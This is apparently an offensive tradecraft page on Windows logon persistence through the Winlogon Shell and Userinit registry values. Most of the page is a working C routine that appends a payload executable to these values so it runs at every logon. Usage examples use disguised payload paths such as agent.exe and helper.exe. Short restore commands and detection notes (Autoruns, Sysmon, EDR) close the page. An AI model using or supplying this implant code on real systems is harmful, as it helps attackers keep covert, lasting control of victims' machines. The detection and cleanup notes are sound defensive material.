# Shell & Userinit (Winlogon) Persistence

## Overview

The Winlogon registry key controls the Windows login process. Two values — `Shell` and `Userinit` — specify what to run when a user logs on. Appending a payload to either value causes it to execute at every logon.

- **MITRE ATT&CK**: T1547.004
- **Privilege**: Administrator (HKLM write required)
- **Trigger**: Every user logon
- **Default values**:
  - `Shell` = `explorer.exe`
  - `Userinit` = `C:\Windows\system32\userinit.exe,`

## Registry Path

```
HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon
    Shell    = "explorer.exe"              → append: "explorer.exe, C:\payload.exe"
    Userinit = "C:\Windows\system32\userinit.exe,"  → append with comma
```

**Important**: Both values support comma-separated lists. Always keep the original value and append to it — removing `explorer.exe` or `userinit.exe` will break logon.

## Complete C Implementation

```c
#include <Windows.h>
#include <strsafe.h>
#include <shlwapi.h>
#include <stdio.h>

#pragma comment(lib, "Shlwapi.lib")
#pragma comment(lib, "Advapi32.lib")

#define WINLOGON_PATH       L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"
#define SHELL_VALUE         L"Shell"
#define USERINIT_VALUE      L"Userinit"
#define MAX_VALUE_LEN       4096

static BOOL IsProcessElevated(void) {
    HANDLE hToken = NULL;
    TOKEN_ELEVATION Elevation = { 0 };
    DWORD dwLen = 0;
    BOOL bElevated = FALSE;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken);
    GetTokenInformation(hToken, TokenElevation, &Elevation, sizeof(TOKEN_ELEVATION), &dwLen);
    bElevated = Elevation.TokenIsElevated;
    if (hToken) CloseHandle(hToken);
    return bElevated;
}

static BOOL ReadRegString(IN HKEY hRoot, IN LPCWSTR pszSubKey,
    IN LPCWSTR pszValueName, OUT LPWSTR pszOut, IN DWORD cchOut) {
    HKEY hKey = NULL;
    DWORD dwType = 0, dwLen = cchOut * sizeof(WCHAR);
    LSTATUS STATUS = RegOpenKeyExW(hRoot, pszSubKey, 0, KEY_QUERY_VALUE, &hKey);
    if (STATUS == ERROR_SUCCESS)
        RegQueryValueExW(hKey, pszValueName, NULL, &dwType, (PBYTE)pszOut, &dwLen);
    if (hKey) RegCloseKey(hKey);
    return (STATUS == ERROR_SUCCESS);
}

static BOOL WriteRegString(IN HKEY hRoot, IN LPCWSTR pszSubKey,
    IN LPCWSTR pszValueName, IN LPCWSTR pszData) {
    HKEY hKey = NULL;
    DWORD dwDisposition = 0;
    DWORD dwLen = (lstrlenW(pszData) + 1) * sizeof(WCHAR);
    LSTATUS STATUS = RegCreateKeyExW(hRoot, pszSubKey, 0, NULL,
        REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, NULL, &hKey, &dwDisposition);
    if (STATUS == ERROR_SUCCESS)
        STATUS = RegSetValueExW(hKey, pszValueName, 0, REG_SZ, (PBYTE)pszData, dwLen);
    if (hKey) RegCloseKey(hKey);
    return (STATUS == ERROR_SUCCESS);
}

// Append payload to Winlogon Shell or Userinit value
// pszTarget: SHELL_VALUE or USERINIT_VALUE
// pszPayload: full path to payload executable
BOOL AppendWinlogonValue(IN LPCWSTR pszTarget, IN LPCWSTR pszPayload) {
    WCHAR szCurrent[MAX_VALUE_LEN]  = { 0 };
    WCHAR szNew[MAX_VALUE_LEN]      = { 0 };
    SIZE_T cchCurrent               = 0;

    if (!IsProcessElevated()) {
        printf("[!] Winlogon modification requires Administrator privileges\n");
        return FALSE;
    }

    // Read current value
    ReadRegString(HKEY_LOCAL_MACHINE, WINLOGON_PATH, pszTarget,
        szCurrent, ARRAYSIZE(szCurrent));
    cchCurrent = lstrlenW(szCurrent);

    printf("[i] Current %ws: %ws\n", pszTarget, szCurrent);

    // Check if payload already present (basic duplicate check)
    if (wcsstr(szCurrent, pszPayload) != NULL) {
        printf("[!] Payload already present in %ws\n", pszTarget);
        return FALSE;
    }

    // Append with comma separator
    // Shell uses: "explorer.exe, C:\payload.exe"
    // Userinit uses: "C:\Windows\system32\userinit.exe, C:\payload.exe,"
    if (cchCurrent > 0 && szCurrent[cchCurrent - 1] != L',')
        StringCchPrintfW(szNew, MAX_VALUE_LEN, L"%s, %s", szCurrent, pszPayload);
    else
        StringCchPrintfW(szNew, MAX_VALUE_LEN, L"%s %s", szCurrent, pszPayload);

    printf("[i] New %ws: %ws\n", pszTarget, szNew);

    if (!WriteRegString(HKEY_LOCAL_MACHINE, WINLOGON_PATH, pszTarget, szNew)) {
        printf("[!] Failed to write %ws\n", pszTarget);
        return FALSE;
    }

    printf("[+] %ws updated successfully\n", pszTarget);
    return TRUE;
}
```

## Usage Examples

```c
// Append to Shell value (runs alongside explorer.exe)
AppendWinlogonValue(L"Shell", L"C:\\ProgramData\\agent.exe");

// Append to Userinit value (runs during user initialization)
AppendWinlogonValue(L"Userinit", L"C:\\Windows\\Tasks\\helper.exe");
```

## Restore / Cleanup

```powershell
# Restore Shell to default
Set-ItemProperty -Path "HKLM:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" `
    -Name "Shell" -Value "explorer.exe"

# Restore Userinit to default
Set-ItemProperty -Path "HKLM:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" `
    -Name "Userinit" -Value "C:\Windows\system32\userinit.exe,"

# View current values
Get-ItemProperty -Path "HKLM:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" |
    Select-Object Shell, Userinit
```

## Behavior Differences

| Value | Runs As | Timing | Notes |
|-------|---------|--------|-------|
| `Shell` | Logged-in user | After desktop loads | Multiple processes can be comma-separated |
| `Userinit` | Logged-in user | During logon init | Ends with comma; sets up user environment |

## Detection Notes

- Autoruns detects modifications to Winlogon Shell/Userinit
- Sysmon Event ID 13: Registry value modification
- Breaking `explorer.exe` or `userinit.exe` will cause login failure — always append, never replace
- EDRs commonly alert on changes to this key
